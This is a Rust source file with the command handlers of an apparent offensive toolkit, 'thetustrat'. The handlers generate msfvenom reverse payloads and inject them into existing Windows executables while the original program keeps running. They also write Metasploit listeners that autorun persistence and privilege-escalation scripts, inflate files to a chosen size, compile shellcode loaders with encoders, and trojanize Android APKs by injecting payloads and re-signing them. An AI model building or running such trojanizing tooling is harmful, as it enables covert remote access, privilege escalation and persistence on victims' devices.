//! Subcommand arguments and their handlers; `main.rs` owns parsing and presentation only.

use std::net::IpAddr;
use std::path::{Path, PathBuf};

use clap::Args;
use serde_json::json;
use thetustrat::apk::{self, KeystoreRef, Via};
use thetustrat::apktool;
use thetustrat::config::{Config, RunContext};
use thetustrat::cpp::{self, BuildSpec, EncoderKind, Target};
use thetustrat::error::FatratError;
use thetustrat::flutter;
use thetustrat::listener::{self, ListenerSpec};
use thetustrat::manifest::Manifest;
use thetustrat::msfvenom::{self, Artifact};
use thetustrat::post::{self, PostOptions, PostScript};
use thetustrat::pump;
use thetustrat::spec::{self, Encoder, Injection, Lhost, PayloadSpec, RouteId};
use thetustrat::verify::ArtifactKind;

use crate::cli::{Outcome, Run};

#[derive(Args)]
pub(crate) struct PayloadArgs {
    /// Closed route table: payload, arch, format and verification kind
    pub(crate) route: RouteId,
    /// Listener address: IP or RFC 1123 hostname
    #[arg(long)]
    pub(crate) lhost: Lhost,
    /// Listener port (1..=65535)
    #[arg(long)]
    pub(crate) lport: u16,
    /// Single msfvenom encoder (no pipelines)
    #[arg(long)]
    pub(crate) encoder: Option<Encoder>,
    /// Output file name inside the output directory (never a path)
    #[arg(long)]
    pub(crate) out: Option<String>,
    /// Directory where verified artifacts are published
    #[arg(long)]
    pub(crate) output_dir: Option<PathBuf>,
    /// Override the msfvenom timeout in seconds
    #[arg(long)]
    pub(crate) timeout: Option<u64>,
    /// Inject into an existing PE instead of a bare payload (msfvenom -x)
    #[arg(long)]
    pub(crate) template: Option<PathBuf>,
    /// Keep the template's original behavior alive as a new thread (msfvenom -k)
    #[arg(long, requires = "template")]
    pub(crate) keep: bool,
    /// Malleable C2 profile file (Metasploit 6.5+); only for the reverse HTTP(S) routes
    #[arg(long)]
    pub(crate) profile: Option<PathBuf>,
    /// Print the exact argv without running anything
    #[arg(long)]
    pub(crate) dry_run: bool,
}

#[derive(Args)]
pub(crate) struct ListenArgs {
    /// Route whose payload the handler catches
    pub(crate) route: RouteId,
    /// Listener address: IP or RFC 1123 hostname
    #[arg(long)]
    pub(crate) lhost: Lhost,
    /// Listener port (1..=65535)
    #[arg(long)]
    pub(crate) lport: u16,
    /// File name inside <output_dir>/listeners (never a path); defaults to <route>_<lport>
    #[arg(long)]
    pub(crate) name: Option<String>,
    /// Stop the handler after the first session
    #[arg(long)]
    pub(crate) exit_on_session: bool,
    /// Run `msfconsole -q -r <rc>` after writing it
    #[arg(long)]
    pub(crate) launch: bool,
    /// Directory where the .rc is written
    #[arg(long)]
    pub(crate) output_dir: Option<PathBuf>,
    /// Override the msfconsole timeout in seconds
    #[arg(long)]
    pub(crate) timeout: Option<u64>,
    /// Print the rendered .rc without writing or launching anything
    #[arg(long)]
    pub(crate) dry_run: bool,
    /// Post script to run automatically on every new session (written next to the handler)
    #[arg(long)]
    pub(crate) autorun: Option<PostScript>,
    /// Malleable C2 profile shared with the payload (Metasploit 6.5+)
    #[arg(long)]
    pub(crate) profile: Option<PathBuf>,
    /// Domain controller IP when the autorun script is privesc-windows
    #[arg(long)]
    pub(crate) rhosts: Option<IpAddr>,
}

#[derive(Args)]
pub(crate) struct PostArgs {
    /// Script from the closed catalog (`--json` on `post` lists it with requirements)
    pub(crate) script: PostScript,
    /// Session id; defaults to the current session (-1)
    #[arg(long)]
    pub(crate) session: Option<u32>,
    /// Listener address for scripts that start a payload (persistence, kernel LPE)
    #[arg(long)]
    pub(crate) lhost: Option<Lhost>,
    /// Listener port for scripts that start a payload
    #[arg(long)]
    pub(crate) lport: Option<u16>,
    /// Domain controller IP (privesc-windows)
    #[arg(long)]
    pub(crate) rhosts: Option<IpAddr>,
    /// File name inside <output_dir>/post (never a path)
    #[arg(long)]
    pub(crate) name: Option<String>,
    /// Directory where the .rc is written
    #[arg(long)]
    pub(crate) output_dir: Option<PathBuf>,
    /// Print the rendered .rc without writing it
    #[arg(long)]
    pub(crate) dry_run: bool,
}

#[derive(Args)]
pub(crate) struct PumpArgs {
    /// File to grow (left untouched)
    pub(crate) input: PathBuf,
    /// Exact size of the output in bytes
    #[arg(long)]
    pub(crate) target: u64,
    /// Output file; defaults to <input dir>/<stem>.pumped.<ext>
    #[arg(long)]
    pub(crate) out: Option<PathBuf>,
    /// Hard cap for the target size in bytes
    #[arg(long, default_value_t = pump::DEFAULT_MAX_BYTES)]
    pub(crate) max: u64,
    /// Print the planned output without writing it
    #[arg(long)]
    pub(crate) dry_run: bool,
}

#[derive(Args)]
pub(crate) struct VerifyArgs {
    /// File to identify
    pub(crate) file: PathBuf,
}

#[derive(Args)]
pub(crate) struct BuildArgs {
    /// windows-x64-gnu | windows-x86-gnu (cross from macOS/Linux) | windows-x64-msvc (Windows host only)
    #[arg(long)]
    pub(crate) target: Target,
    /// Raw input file the template consumes
    #[arg(long)]
    pub(crate) shellcode: PathBuf,
    /// In-process encoder applied before compiling (x86 only)
    #[arg(long)]
    pub(crate) encoder: Option<EncoderKind>,
    /// Output file name inside the output directory (never a path)
    #[arg(long)]
    pub(crate) out: Option<String>,
    /// Directory where verified artifacts are published
    #[arg(long)]
    pub(crate) output_dir: Option<PathBuf>,
    /// Override the compiler timeout in seconds
    #[arg(long)]
    pub(crate) timeout: Option<u64>,
    /// Print the exact argv without compiling anything
    #[arg(long)]
    pub(crate) dry_run: bool,
}

#[derive(Args)]
pub(crate) struct ApkArgs {
    /// Listener address: IP or RFC 1123 hostname
    #[arg(long)]
    pub(crate) lhost: Lhost,
    /// Listener port (1..=65535)
    #[arg(long)]
    pub(crate) lport: u16,
    /// Carrier build route
    #[arg(long, value_enum, default_value_t = Via::Flutter)]
    pub(crate) via: Via,
    /// Existing APK to inject into (required by --via apktool)
    #[arg(long)]
    pub(crate) input: Option<PathBuf>,
    /// Release keystore (kept outside the repo, 0600)
    #[arg(long)]
    pub(crate) keystore: PathBuf,
    /// Alias of the release key inside the keystore
    #[arg(long)]
    pub(crate) ks_alias: String,
    /// Environment variable that holds the keystore password (never a command-line value)
    #[arg(long, default_value = "THETUSTRAT_KEYSTORE_PASS")]
    pub(crate) store_pass_env: String,
    /// Environment variable that holds the key password (defaults to the store password)
    #[arg(long)]
    pub(crate) key_pass_env: Option<String>,
    /// Output file name inside the output directory (never a path)
    #[arg(long)]
    pub(crate) out: Option<String>,
    /// Directory where verified artifacts are published
    #[arg(long)]
    pub(crate) output_dir: Option<PathBuf>,
}

pub(crate) fn context(
    home: &Path,
    output_dir: Option<&PathBuf>,
    timeout: Option<(&str, u64)>,
) -> Result<RunContext, FatratError> {
    let mut config = Config::load(home)?;
    if let Some(dir) = output_dir {
        config.output_dir = dir.clone();
    }
    if let Some((tool, secs)) = timeout {
        config.timeouts.insert(tool.into(), secs);
    }
    RunContext::new(home, &config)
}

fn planned(artifact: Artifact, rc: Option<String>) -> Run {
    Run {
        artifact,
        manifest: None,
        rc,
        launched: None,
    }
}

async fn recorded(
    ctx: RunContext,
    mut manifest: Manifest,
    artifact: Artifact,
    tool_names: &[&str],
) -> Result<Run, FatratError> {
    manifest.push(&artifact)?;
    let path = manifest.finish(&ctx, tool_names).await?;
    Ok(Run {
        artifact,
        manifest: Some(path),
        rc: None,
        launched: None,
    })
}

pub(crate) async fn payload(args: &PayloadArgs, home: &Path) -> Result<Outcome, FatratError> {
    let spec = PayloadSpec {
        route: args.route,
        lhost: spec::resolve_lhost(args.lhost.clone())?,
        lport: args.lport,
        encoder: args.encoder,
        out: args.out.clone(),
        injection: args.template.clone().map(|template| Injection {
            template,
            keep: args.keep,
        }),
        profile: args.profile.clone(),
    };
    let manifest = Manifest::new(serde_json::to_value(&spec).map_err(crate::cli::json_err)?);
    let ctx = context(
        home,
        args.output_dir.as_ref(),
        args.timeout.map(|secs| (msfvenom::DEP, secs)),
    )?;
    let artifact = msfvenom::generate(&ctx, &spec, args.dry_run).await?;
    let run = if args.dry_run {
        planned(artifact, None)
    } else {
        recorded(ctx, manifest, artifact, &[msfvenom::DEP]).await?
    };
    Ok(Outcome::Run(run))
}

pub(crate) async fn listen(args: &ListenArgs, home: &Path) -> Result<Outcome, FatratError> {
    let mut spec = ListenerSpec::new(
        args.route,
        spec::resolve_lhost(args.lhost.clone())?,
        args.lport,
        args.exit_on_session,
    );
    spec.profile = args.profile.clone();
    let name = args
        .name
        .clone()
        .unwrap_or_else(|| format!("{}_{}", args.route.name(), args.lport));
    listener::check_name(&name)?;
    let ctx = context(
        home,
        args.output_dir.as_ref(),
        args.timeout.map(|secs| (listener::DEP, secs)),
    )?;
    let autorun_path = args.autorun.map(|script| post::rc_path(&ctx, script, None));
    let rc = listener::render_rc_with_autorun(&spec, autorun_path.as_deref())?;
    let manifest = Manifest::new(json!({
        "route": args.route,
        "lhost": args.lhost,
        "lport": args.lport,
        "name": name,
        "launch": args.launch && !args.dry_run,
        "exit_on_session": args.exit_on_session,
        "autorun": args.autorun,
    }));
    let post_opts = PostOptions {
        session: None,
        lhost: Some(spec::resolve_lhost(args.lhost.clone())?),
        lport: Some(args.lport),
        rhosts: args.rhosts,
    };
    if args.dry_run {
        let rc = match args.autorun {
            Some(script) => format!(
                "{rc}\n# autorun script:\n{}",
                post::render(script, &post_opts)?
            ),
            None => rc,
        };
        return Ok(Outcome::Run(planned(
            Artifact {
                path: listener::rc_path(&ctx, &name),
                kind: ArtifactKind::Text,
                argv: Vec::new(),
                bytes: None,
                sha256: None,
            },
            Some(rc),
        )));
    }
    if let Some(script) = args.autorun {
        post::write_rc(&ctx, script, &post_opts, None)?;
    }
    let mut artifact = listener::write_rendered(&ctx, &rc, &name)?;
    let launched = if args.launch {
        Some(listener::launch(&ctx, &artifact.path).await?.checked()?)
    } else {
        None
    };
    if let Some(out) = &launched {
        artifact.argv = out.argv.clone();
    }
    let mut run = recorded(ctx, manifest, artifact, &[listener::DEP]).await?;
    run.launched = launched;
    Ok(Outcome::Run(run))
}

pub(crate) async fn post_cmd(args: &PostArgs, home: &Path) -> Result<Outcome, FatratError> {
    let opts = PostOptions {
        session: args.session,
        lhost: args.lhost.clone().map(spec::resolve_lhost).transpose()?,
        lport: args.lport,
        rhosts: args.rhosts,
    };
    let rc = post::render(args.script, &opts)?;
    let ctx = context(home, args.output_dir.as_ref(), None)?;
    let path = post::rc_path(&ctx, args.script, args.name.as_deref());
    let manifest = Manifest::new(json!({
        "post": args.script,
        "session": args.session,
        "lhost": args.lhost,
        "lport": args.lport,
        "rhosts": args.rhosts,
        "intrusive": args.script.intrusive(),
    }));
    if args.dry_run {
        return Ok(Outcome::Run(planned(
            Artifact {
                path,
                kind: ArtifactKind::Text,
                argv: Vec::new(),
                bytes: None,
                sha256: None,
            },
            Some(rc),
        )));
    }
    let artifact = post::write_rc(&ctx, args.script, &opts, args.name.as_deref())?;
    let mut run = recorded(ctx, manifest, artifact, &[listener::DEP]).await?;
    run.rc = Some(rc);
    Ok(Outcome::Run(run))
}

pub(crate) async fn pump_cmd(args: &PumpArgs, home: &Path) -> Result<Outcome, FatratError> {
    let out = args.out.clone().unwrap_or_else(|| pumped_name(&args.input));
    let argv = vec![
        "thetustrat".to_owned(),
        "pump".to_owned(),
        args.input.display().to_string(),
        "--target".to_owned(),
        args.target.to_string(),
        "--max".to_owned(),
        args.max.to_string(),
    ];
    let ctx = context(home, None, None)?;
    let manifest = Manifest::new(json!({
        "input": args.input,
        "target": args.target,
        "max": args.max,
    }));
    if args.dry_run {
        let kind = crate::cli::identify(&std::fs::read(&args.input)?);
        return Ok(Outcome::Run(planned(
            Artifact {
                path: out,
                kind,
                argv,
                bytes: None,
                sha256: None,
            },
            None,
        )));
    }
    let (input, target, max) = (args.input.clone(), args.target, args.max);
    let pumped = tokio::task::spawn_blocking(move || pump::pump(&input, target, &out, max))
        .await
        .map_err(|e| FatratError::Tool(format!("pump task: {e}")))?
        .map_err(|e| FatratError::Tool(e.to_string()))?;
    let inspected = crate::cli::inspect(&pumped.path)?;
    let artifact = Artifact {
        path: pumped.path,
        kind: inspected.kind,
        argv,
        bytes: Some(inspected.verified.bytes),
        sha256: Some(inspected.verified.sha256),
    };
    Ok(Outcome::Run(recorded(ctx, manifest, artifact, &[]).await?))
}

fn pumped_name(input: &Path) -> PathBuf {
    let name = input.file_name().unwrap_or_default().to_string_lossy();
    let (stem, ext) = match name.rsplit_once('.') {
        Some((stem, ext)) if !stem.is_empty() => (stem, format!(".{ext}")),
        _ => (name.as_ref(), String::new()),
    };
    input.with_file_name(format!("{stem}.pumped{ext}"))
}

pub(crate) async fn build_cmd(args: &BuildArgs, home: &Path) -> Result<Outcome, FatratError> {
    let spec = BuildSpec::new(args.target, args.encoder, args.out.clone());
    let dep = cpp::deps(args.target)?;
    let manifest = Manifest::new(json!({
        "build": format!("{spec:?}"),
        "shellcode": args.shellcode,
    }));
    let ctx = context(
        home,
        args.output_dir.as_ref(),
        args.timeout.map(|secs| (dep.name.as_str(), secs)),
    )?;
    let artifact = cpp::build(&ctx, &spec, &args.shellcode, args.dry_run).await?;
    let run = if args.dry_run {
        planned(artifact, None)
    } else {
        recorded(ctx, manifest, artifact, &[dep.name.as_str()]).await?
    };
    Ok(Outcome::Run(run))
}

fn secret(env: &str) -> Result<String, FatratError> {
    std::env::var(env).map_err(|_| FatratError::Spec {
        field: "/password_env".into(),
        value: env.into(),
        reason: "environment variable is not set; passwords never travel on the command line"
            .into(),
    })
}

pub(crate) async fn apk_cmd(args: &ApkArgs, home: &Path) -> Result<Outcome, FatratError> {
    let store_pass = secret(&args.store_pass_env)?;
    let key_pass = match &args.key_pass_env {
        Some(env) => secret(env)?,
        None => store_pass.clone(),
    };
    let keystore = KeystoreRef {
        path: args.keystore.clone(),
        alias: args.ks_alias.clone(),
        store_pass,
        key_pass,
    };
    let spec = PayloadSpec {
        route: RouteId::AndroidApkRaw,
        lhost: spec::resolve_lhost(args.lhost.clone())?,
        lport: args.lport,
        encoder: None,
        out: args.out.clone(),
        injection: None,
        profile: None,
    };
    let manifest = Manifest::new(json!({
        "route": spec.route,
        "lhost": args.lhost,
        "lport": args.lport,
        "via": format!("{:?}", args.via),
        "keystore": args.keystore,
    }));
    let ctx = context(home, args.output_dir.as_ref(), None)?;
    let artifact = match args.via {
        Via::Apktool => {
            let input = args.input.clone().ok_or_else(|| FatratError::Spec {
                field: "/input".into(),
                value: "apktool".into(),
                reason: "--via apktool needs --input <apk>".into(),
            })?;
            apktool::build(&ctx, &spec, keystore, &input).await?
        }
        Via::Flutter => apk::build_carrier(&ctx, &spec, Via::Flutter, keystore).await?,
    };
    Ok(Outcome::Run(
        recorded(ctx, manifest, artifact, flutter::DEPS).await?,
    ))
}
